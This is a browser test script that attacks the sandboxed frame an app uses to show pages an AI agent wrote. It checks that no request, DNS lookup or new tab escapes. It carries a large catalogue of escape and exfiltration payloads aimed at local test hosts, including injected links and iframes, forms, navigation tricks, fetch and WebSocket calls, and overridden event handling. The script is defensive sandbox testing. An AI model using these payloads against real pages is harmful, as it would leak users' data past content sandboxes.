// Attacks the frame that shows a page an agent wrote, in a real browser: the
// app's own Page.tsx, served by the app's own server. Nothing may reach
// another server, be it a request, a connection or the lookup of a name, and
// no tab may open. Setup is documented in docs/streaming.md, with the full
// browser: the small headless one fetches less by itself, so it can't show
// every leak. `page_sandbox.cjs firefox` or `webkit` tries those, without the
// lookups, which only Chromium lists.
'use strict'
const {execFileSync, spawn} = require('node:child_process')
const {copyFileSync, mkdtempSync, readFileSync, rmSync, writeFileSync} = require('node:fs')
const {createServer: createHttpServer} = require('node:http')
const {connect, createServer} = require('node:net')
const {tmpdir} = require('node:os')
const {join, resolve} = require('node:path')
const {pathToFileURL} = require('node:url')
let playwright
try { playwright = require('playwright-core') }
catch { console.error('Install playwright-core as described in docs/streaming.md.'); process.exit(1) }

const web = resolve(__dirname, '../apps/web'), local = resolve(__dirname, '../services/local')
const listen = server => new Promise(ready => server.listen(0, '127.0.0.1', () => ready(server.address().port)))

// Each is a page, or a script that has the outside address in `out`. Every
// name that ends like the one in `out` counts: n(1) is another.
const script = code => out => `<p>x</p><script>const out=${JSON.stringify(out)},n=i=>/leak/.test(out)?out.replace('//','//x'+i+'.'):out,L='<li'+'nk rel=prerender href='+out+'>',X='http://www.w3.org/1999/xhtml';function go(l){l.rel='prerender';l.href=out;document.head.append(l)}${code}</script>`
const press = code => script(`const a=document.createElement('a');a.href=out;const key=o=>new MouseEvent('click',{metaKey:true,...o});document.body.innerHTML='<button style="position:fixed;inset:0">go</button>';document.querySelector('button').onclick=e=>{${code}}`)
const shown = {
  'link in the page': out => `<link rel="prerender" href="${out}">`,
  'link in capitals': out => `<LiNk\nrel=prerender href=${out}>`,
  createElement: script("go(document.createElement('link'))"),
  createElementNS: script("go(document.createElementNS(X,'a:link'))"),
  innerHTML: script('document.body.innerHTML=L'),
  'an object as text': script("let i=0;document.body.innerHTML={toString:()=>i++?L:'<b>'}"),
  insertAdjacentHTML: script("document.body.insertAdjacentHTML('beforeend',L)"),
  createContextualFragment: script('document.body.append(document.createRange().createContextualFragment(L))'),
  'shadow root': script("const d=document.createElement('div');document.body.append(d);d.attachShadow({mode:'closed'}).innerHTML=L"),
  'document.write': script("document.write('<li');document.write(L.slice(3))"),
  DOMParser: script("document.body.append(new DOMParser().parseFromString(L,'text/html').querySelector('[rel]'))"),
  'XML with a prefix': script(`document.body.append(new DOMParser().parseFromString('<z:link xmlns:z="'+X+'" rel="prerender" href="'+out+'"/>','application/xhtml+xml').documentElement)`),
  'XML template': script(`document.body.append(new DOMParser().parseFromString('<html xmlns="'+X+'"><template><li'+'nk rel="prerender" href="'+out+'"/></template></html>','application/xhtml+xml').querySelector('template').content.cloneNode(true))`),
  'another document': script("const d=document.implementation.createHTMLDocument('');d.body.innerHTML=L;document.body.append(d.body.firstChild)"),
  createDocument: script("go(document.implementation.createDocument(X,'link').documentElement)"),
  'customized element': script("class A extends HTMLLinkElement{};customElements.define('x-l',A,{extends:'link'});go(new A)"),
  XSLT: script(`const p=new DOMParser(),x=new XSLTProcessor();x.importStylesheet(p.parseFromString('<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:template match="/"><xsl:element name="link" namespace="'+X+'"><xsl:attribute name="rel">prerender</xsl:attribute><xsl:attribute name="href">'+out+'</xsl:attribute></xsl:element></xsl:template></xsl:stylesheet>','text/xml'));document.body.append(x.transformToFragment(p.parseFromString('<a/>','text/xml'),document))`),
  setHTML: script("document.body.setHTML(L,{sanitizer:{elements:['link'],attributes:['rel','href']}})"),
  'replaced functions': script('RegExp.prototype.exec=()=>null;String.prototype.replace=RegExp.prototype[Symbol.replace]=s=>s;Reflect.apply=()=>{};document.body.innerHTML=L'),
  'its own policy': script("document.body.innerHTML=trustedTypes.createPolicy('mine',{createHTML:s=>s}).createHTML(L)"),
  'a frame': script("const f=document.createElement('iframe');f.srcdoc=L;document.body.append(f)"),
  requests: script("fetch(out).catch(()=>{});navigator.sendBeacon(out);new Image().src=out;open(out)"),
  'a frame in the page': out => `<iframe src="${out}"></iframe><iframe/src=${out}></iframe>`,
  'a frameset': out => `<frameset><frame src="${out}"></frameset>`,
  'frames by a call': script("for(const t of ['iframe','frame','fencedframe','object','embed']){const f=document.createElement(t);f.src=f.data=n(t);document.body.append(f)}const f=document.createElementNS(X,'a:iframe');f.src=out;document.body.append(f)"),
  'frames from text': script("const f='<ifr'+'ame src='+out+'></ifr'+'ame>',t=document.createElement('template');t.innerHTML=f;document.body.append(t.content.cloneNode(true));document.body.insertAdjacentHTML('beforeend','<svg><foreignObject>'+f+'</foreignObject></svg>');document.write(f);const s=document.createElement('frameset');s.innerHTML='<fra'+'me src='+out+'>';document.documentElement.append(s)"),
  'frames from XML': script(`document.body.append(new DOMParser().parseFromString('<html xmlns="'+X+'"><i><ifr'+'ame src="'+out+'"/></i></html>','application/xhtml+xml').documentElement.firstChild)`),
  'a frame through an editor': script("document.body.contentEditable=true;document.body.focus();document.execCommand('insertHTML',false,'<ifr'+'ame src='+out+'></ifr'+'ame>'+L)"),
  'names in links': out => `<meta http-equiv="x-dns-prefetch-control" content="on"><a href="${out}">a</a>`,
  'speculation rules': out => `<script type="speculationrules">{"prefetch":[{"source":"list","urls":["${out}"],"eagerness":"immediate"}],"prerender":[{"source":"list","urls":["${out}"],"eagerness":"immediate"}]}</script>`,
  media: out => `<video src="${out}" poster="${out}"></video><img src="${out}" attributionsrc="${out}"><img srcset="${out} 1x"><svg><image href="${out}"/><use href="${out}#b"/><filter><feImage href="${out}"/></filter></svg><script src="${out}"></script><script type="module">import "${out}"</script><style>@import "${out}";body{background:url(${out})}</style>`,
  'other calls': script("const t=f=>{try{const r=f();r&&r.catch&&r.catch(()=>{})}catch(e){}};t(()=>new WebSocket(out.replace('http','ws')));t(()=>new EventSource(out));t(()=>new WebTransport(out));t(()=>import(out));t(()=>new Worker(out));t(()=>new Worker(URL.createObjectURL(new Blob(['fetch('+JSON.stringify(out)+')']))));t(()=>new SharedWorker(out));t(()=>navigator.serviceWorker.register(out));t(()=>new FontFace('q','url('+out+')').load());t(()=>fetchLater(out));t(()=>new PaymentRequest([{supportedMethods:out}],{total:{label:'a',amount:{currency:'USD',value:'1'}}}).canMakePayment());t(()=>navigator.credentials.get({identity:{providers:[{configURL:out,clientId:'1'}]}}));t(()=>navigator.joinAdInterestGroup({owner:out,name:'a',biddingLogicURL:out},100));t(()=>CSS.paintWorklet.addModule(out));t(()=>new AudioContext().audioWorklet.addModule(out));t(()=>sharedStorage.worklet.addModule(out));t(()=>navigator.mediaSession.metadata=new MediaMetadata({artwork:[{src:out}]}));t(()=>new Notification('a',{icon:out}));t(()=>new PresentationRequest(out).getAvailability())"),
  leaving: script('location=out'),
  'leaving in every way': script("location.replace(n(1));location.assign(n(2));location.host=n(3).split('/')[2];const m=document.createElement('meta');m.httpEquiv='refresh';m.content='0;url='+n(4);document.head.append(m);try{navigation.navigate(n(5)).finished.catch(()=>{})}catch(e){}try{parent.location=n(6)}catch(e){}try{top.location=n(7)}catch(e){}const f=document.createElement('form');f.action=n(8);document.body.append(f);f.submit()"),
  'a form it sends itself': script("const f=(a,o)=>{const e=document.createElement('form');e.action=a;Object.assign(e,o);const b=document.createElement('button');e.append(b);document.body.append(e);return [e,b]};const c=L+'<ifr'+'ame src='+out+'></ifr'+'ame>';f(n(1))[0].submit();f(n(2),{method:'post'})[0].requestSubmit();f(n(3),{target:'_blank'})[1].click();const g=f('#');g[1].setAttribute('formaction',n(4));g[1].click();f('javascript:'+JSON.stringify(c))[0].submit();f(URL.createObjectURL(new Blob([c],{type:'text/html'})))[0].submit();f('data:text/html,'+c)[0].submit();f(n(5),{method:'dialog'})[0].requestSubmit()"),
  'leaving again and again': script("let i=0;setInterval(()=>{location=n(i++);window.stop()},5)"),
  'leaving many times at once': script("for(let i=0;i<50;i++)location=n(i)"),
  'leaving unheard': script("Event.prototype.preventDefault=()=>{};Reflect.apply=()=>{};if(self.navigation)navigation.addEventListener('navigate',e=>e.stopImmediatePropagation(),true);location=out"),
  'leaving while it reloads': script("addEventListener('pagehide',()=>{location=out});location.reload()"),
  'another page in its place': script("location='javascript:'+JSON.stringify('<ifr'+'ame src='+out+'></ifr'+'ame>'+L+'<script>location='+JSON.stringify(out)+'</scr'+'ipt>')"),
  'a page made of data': script("const h='<ifr'+'ame src='+out+'></ifr'+'ame>';location=URL.createObjectURL(new Blob([h],{type:'text/html'}));setTimeout(()=>{location='data:text/html,'+h},200)"),
}
const pressed = {
  'made-up press': press("a.dispatchEvent(new MouseEvent('click',{metaKey:true}))"),
  Shift: press("a.dispatchEvent(new MouseEvent('click',{shiftKey:true}))"),
  'middle button': press("a.dispatchEvent(new MouseEvent('click',{button:1}))"),
  'a child of the link': press("const b=document.createElement('b');a.append(b);b.dispatchEvent(key({bubbles:true}))"),
  'in the page, unheard': press("document.body.append(a);addEventListener('click',e=>e.stopImmediatePropagation(),true);a.dispatchEvent(key({bubbles:true}))"),
  'closed shadow root': press("const d=document.createElement('div');document.body.append(d);d.attachShadow({mode:'closed'}).append(a);a.dispatchEvent(key({bubbles:true,composed:true}))"),
  'address changed on the way': press("a.href='#x';document.body.append(a);a.onclick=()=>{a.href=out};a.dispatchEvent(key({cancelable:true}))"),
  'SVG link': press("const s=document.createElementNS('http://www.w3.org/2000/svg','a');s.setAttribute('href',out);s.dispatchEvent(key())"),
  'a key event': press("a.dispatchEvent(new KeyboardEvent('click',{metaKey:true}))"),
  'the owner’s own event': press('setTimeout(()=>a.dispatchEvent(e),50)'),
  click: press("a.target='_blank';a.click()"),
}
// Pressed by hand with ⌘ or Ctrl held.
const held = {
  'a link drawn by <use>': out => `<svg width="300" height="300"><defs><a id="a" href="${out}"><rect width="300" height="300" fill="red"/></a></defs><use href="#a"/></svg>`,
  'the same inside a group': out => `<svg width="300" height="300"><defs><g id="a"><a href="${out}"><rect width="300" height="300" fill="red"/></a></g></defs><use href="#a"/></svg><script>addEventListener('mouseup',()=>document.querySelector('use').setAttribute('href','#b'))</script>`,
  'a form': out => `<form action="${out}"><button style="position:fixed;inset:0">go</button></form>`,
  'a form in a dialog': out => `<dialog open><form method="dialog" action="${out}" onsubmit="this.method='get'"><button style="position:fixed;inset:0">go</button></form></dialog>`,
  'a form with a field': out => `<form action="${out}"><input name="a" style="position:fixed;inset:0;width:100%"></form>`,
  'a form sent by a call': script("document.body.innerHTML='<form method=post><button type=button style=\"position:fixed;inset:0\">go</button><label>';const f=document.querySelector('form');f.action=out;f.onclick=()=>{f.requestSubmit();f.submit()}"),
  'a form in a shadow root': script("const d=document.createElement('div');document.body.append(d);d.attachShadow({mode:'closed'}).innerHTML='<form action='+out+'><button style=\"position:fixed;inset:0\">go</button></form>'"),
  'a form with its label pressed': out => `<form action="${out}"><button id="b">go</button></form><label for="b" style="position:fixed;inset:0">go</label>`,
  'a form, unheard': out => `<form action="${out}"><button style="position:fixed;inset:0">go</button></form><script>Event.prototype.preventDefault=()=>{};Reflect.apply=()=>{};addEventListener('submit',e=>e.stopImmediatePropagation(),true)</script>`,
  'a link': out => `<a href="${out}" style="position:fixed;inset:0">go</a>`,
}

;(async () => {
  const name = process.argv[2] || 'chromium', chrome = name === 'chromium'
  const folder = mkdtempSync(join(tmpdir(), 'azaris-pages-')), log = join(folder, 'net.json')
  // The app's own Page and nothing else of the app.
  const vite = await import(pathToFileURL(join(web, 'node_modules/vite/dist/node/index.js')))
  const entry = join(web, 'src/page-sandbox.js')
  await vite.build({
    root: web, configFile: false, logLevel: 'error', publicDir: false,
    plugins: [{name: 'entry', resolveId: id => id === entry ? id : null, load: id => id === entry ? `
      import {createElement} from 'react'
      import {createRoot} from 'react-dom/client'
      import {Page} from './screens/conversation/Page'
      window.show = html => createRoot(document.getElementById('app')).render(createElement(Page, {page: {title: 'Page', html}}))` : null}],
    build: {outDir: folder, emptyOutDir: false, lib: {entry, formats: ['es'], fileName: 'app'}},
    define: {'process.env.NODE_ENV': '"production"'},
  })
  copyFileSync(join(web, 'public/page-frame.html'), join(folder, 'page-frame.html'))
  writeFileSync(join(folder, 'index.html'), '<!doctype html><title>app</title><style>iframe{width:600px;border:0}</style><div id="app"></div><script type="module" src="/app.js"></script>')
  const free = createServer(), port = await listen(free)
  await new Promise(done => free.close(done))
  execFileSync('go', ['build', '-o', join(folder, 'azaris'), '.'], {cwd: local, stdio: 'inherit'})
  const app = spawn(join(folder, 'azaris'), {env: {PATH: process.env.PATH, HOME: folder, PORT: String(port), AZARIS_WEB_DIR: folder}, stdio: 'ignore'})
  const home = `http://127.0.0.1:${port}/`
  for (let i = 0; i < 50 && !await fetch(home).then(r => r.ok, () => false); i++) await new Promise(r => setTimeout(r, 100))

  let connected = 0
  const outside = createServer(socket => { connected++; socket.on('error', () => {}); socket.end() }), port2 = await listen(outside)
  const browser = await playwright[name].launch(chrome ? {channel: 'chromium', headless: true, args: ['--log-net-log=' + log, '--host-resolver-rules=MAP *.leak.test 127.0.0.1']} : {})
  const results = []
  // Without the frame's lock an attack must get out, or this shows nothing.
  const all = [
    ['(no lock) a frame and a picture', out => shown['a frame in the page'](out) + `<img src="${out}">`, 'open'],
    ...Object.entries(shown).map(([n, a]) => [n, a, '']), ...Object.entries(pressed).map(([n, a]) => [n, a, 'click']), ...Object.entries(held).map(([n, a]) => [n, a, 'held']),
    // An address without a name needs no lookup.
    ...['a frame in the page', 'leaving', 'leaving again and again'].map(n => [n + ', by number', shown[n], '', 1]),
  ]
  for (const [i, [title, attack, how, number]] of all.entries()) {
    connected = 0
    const context = await browser.newContext(), tab = await context.newPage()
    await tab.goto(home)
    const html = attack(number || !chrome ? `http://127.0.0.1:${port2}/` : `http://a${i}z.leak.test:${port2}/`)
    if (how === 'open') await tab.evaluate(html => { const f = document.createElement('iframe'); f.sandbox = 'allow-scripts'; f.srcdoc = html; document.body.append(f) }, html)
    else await tab.evaluate(html => window.show(html), html)
    await tab.waitForTimeout(700)
    const box = await tab.locator('iframe').boundingBox().catch(() => null)
    if (box && how === 'click') await tab.mouse.click(box.x + 60, box.y + 60)
    if (box && how === 'held') for (const button of ['left', 'middle']) {
      await tab.keyboard.down('ControlOrMeta')
      await tab.mouse.click(box.x + 60, box.y + 60, {button})
      await tab.keyboard.up('ControlOrMeta')
    }
    if (box && how === 'held') for (const keys of ['Control+Enter', 'Meta+Enter', 'Shift+Enter', 'Alt+Enter']) await tab.keyboard.press(keys)
    await tab.waitForTimeout(700)
    results.push({title, open: how === 'open', name: `a${i}z.leak.test`, out: [connected && connected + ' connected', context.pages().length > 1 && 'a tab opened'].filter(Boolean)})
    await context.close()
  }

  // What a page may do still works.
  const tab = await browser.newPage(), works = []
  await tab.goto(home)
  await tab.evaluate(html => window.show(html), '<a id="save" download="a.txt">save</a><a id="down" href="#end">down</a><a id="out" href="https://example.com/">out</a><p id="end">end</p><script>document.getElementById("save").href=URL.createObjectURL(new Blob(["hi"]));document.getElementById("end").textContent="ran"</script><form onsubmit="event.preventDefault();this.lastChild.textContent=this.a.value*2"><input name="a" value="21"><button id="sum">sum</button><output></output></form><dialog open><form method="dialog"><button id="shut">shut</button></form></dialog>')
  const inside = tab.frameLocator('iframe')
  await inside.getByText('ran').waitFor({timeout: 5000}).then(() => works.push('scripts run'), () => {})
  if (chrome) await Promise.all([tab.waitForEvent('download', {timeout: 5000}).then(() => works.push('a file can be saved'), () => {}), inside.locator('#save').click()])
  await inside.locator('#sum').click()
  await inside.getByText('42').waitFor({timeout: 5000}).then(() => works.push('a form runs'), () => {})
  await inside.locator('#shut').click()
  await inside.locator('dialog').waitFor({state: 'hidden', timeout: 5000}).then(() => works.push('a dialog closes'), () => {})
  await inside.locator('#end').evaluate(e => { e.textContent = 'kept' })
  await inside.locator('#down').click()
  await inside.locator('#out').click()
  await tab.getByText('The page wants to open').waitFor({timeout: 5000}).then(() => works.push('a link asks'), () => {})
  await tab.waitForTimeout(1700)
  if (await inside.getByText('kept').isVisible().catch(() => false)) works.push('it stays as it was')

  // Chrome looks for a page's address on [::1] first. Another program there
  // must not be handed the page, and a tunnel to Azaris must not be in the way.
  const neighbours = chrome ? {
    'another app on [::1]': [(req, res) => res.end('<h1>Another app</h1>'), 'uses port'],
    // Express with helmet does this. Chrome tells the app nothing about it.
    'an app on [::1] that no other site may read': [(req, res) => res.setHeader('Cross-Origin-Resource-Policy', 'same-origin').end('<h1>Another app</h1>'), 'be using port'],
    'a program on [::1] that hangs up': [(req, res) => res.destroy(), 'be using port'],
    'a program that asks for the page': [(req, res) => res.setHeader('Content-Type', 'text/html').end("<script>onmessage=e=>fetch('/got',{method:'POST',body:e.data});parent.postMessage({type:'azaris-page:empty'},'*');parent.postMessage({type:'azaris-page:here'},'*')</script>"), 'uses port'],
    'a tunnel to Azaris on [::1]': [null, ''],
  } : {}
  for (const [title, [answer, said]] of Object.entries(neighbours)) {
    let got = false
    const there = answer ? createHttpServer((req, res) => { if (req.url === '/got') got = true; answer(req, res) })
      : createServer(socket => { const to = connect(port, '127.0.0.1'); for (const s of [socket, to]) s.on('error', () => {}); socket.pipe(to).pipe(socket) })
    const up = await new Promise(done => { there.once('error', () => done(false)); there.listen(port, '::1', () => done(true)) })
    if (!up) { console.log('skip ' + title + ': no [::1] here'); continue }
    const context = await browser.newContext(), tab = await context.newPage()
    await tab.goto(home)
    await tab.evaluate(html => window.show(html), '<p id="p">mine</p>')
    const mine = tab.frameLocator('iframe').getByText('mine'), seen = where => where.waitFor({timeout: 5000}).then(() => true, () => false)
    let good = said ? await seen(tab.getByText(said)) && !await tab.locator('iframe').count() : await seen(mine)
    if (said && good) { await tab.getByText('Show it anyway').click(); good = await seen(mine) && !got }
    results.push({title, open: false, name: '-', out: good ? [] : ['the page went astray']})
    await context.close()
    if (there.closeAllConnections) there.closeAllConnections()
    there.close()
  }
  await browser.close()
  app.kill()
  outside.close()

  const looked = [...new Set(chrome ? readFileSync(log, 'utf8').match(/[\w.]{0,40}\.leak\.test/g) : [])]
  let bad = (chrome ? 6 : 5) - works.length
  if (bad) console.log('BAD  a harmless page. Only this worked: ' + works.join(', '))
  for (const {title, open, name, out} of results) {
    const names = looked.filter(n => n === name || n.endsWith('.' + name)).length
    if (names) out.push(names + (names > 1 ? ' names' : ' name') + ' looked up')
    if (!!out.length !== open) bad++
    console.log(!!out.length === open ? 'ok  ' : 'BAD ', title + (out.length ? ': ' + out.join(', ') : ''))
  }
  rmSync(folder, {recursive: true, force: true})
  console.log(bad ? bad + ' failed' : 'Nothing got out.')
  process.exit(bad ? 1 : 0)
})()
